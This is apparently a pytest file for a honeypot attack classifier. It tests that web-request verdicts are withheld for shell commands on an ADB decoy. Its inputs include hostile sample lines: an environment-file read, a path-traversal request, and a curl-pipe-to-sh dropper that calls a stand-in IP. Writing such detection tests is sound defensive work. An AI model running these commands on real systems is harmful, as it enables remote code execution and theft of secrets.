"""On the ADB decoy, verdicts about a web request do not describe a shell line or a pushed file.

Measured 2026-12-03 on two sensors, after the label repair of 11-30 turned pattern rows into
labels: `CREDENTIAL` on a format string inside a pushed file (183 rows), `SCANNER` on tool
names inside a pushed binary (65), `LFI` on a shell reading `/proc/self/...` (188).
"""

import json

import pytest

from honeylens.classification.attack_classifier import classify_event_row


def _types(command: str, protocol: str = "adb", phase: str = "shell_command") -> set[str]:
    event = {"phase": phase, "command": command}
    return {hit[0] for hit in classify_event_row(json.dumps(event), protocol, event)}


@pytest.mark.parametrize(
    "command",
    [
        "cat /proc/self/environ",
        "printf 'login:username:user:%s password=%s' a b",
        "strings /data/local/tmp/x # masscan metasploit dirbuster",
    ],
)
def test_web_request_verdicts_are_withheld_on_adb(command):
    assert not _types(command) & {"LFI", "CREDENTIAL", "SCANNER"}


def test_the_same_lines_keep_their_verdicts_elsewhere():
    # The gate is about the decoy, not about the rules: over HTTP these are what they say.
    assert "LFI" in _types("GET /?f=../../proc/self/environ HTTP/1.1", protocol="http", phase="request")  # fmt: skip


def test_a_dropper_on_adb_is_still_rce():
    line = "cd /data/local/tmp; curl -fsSL http://198.51.100.7/w.sh | sh"
    assert "RCE" in _types(line)
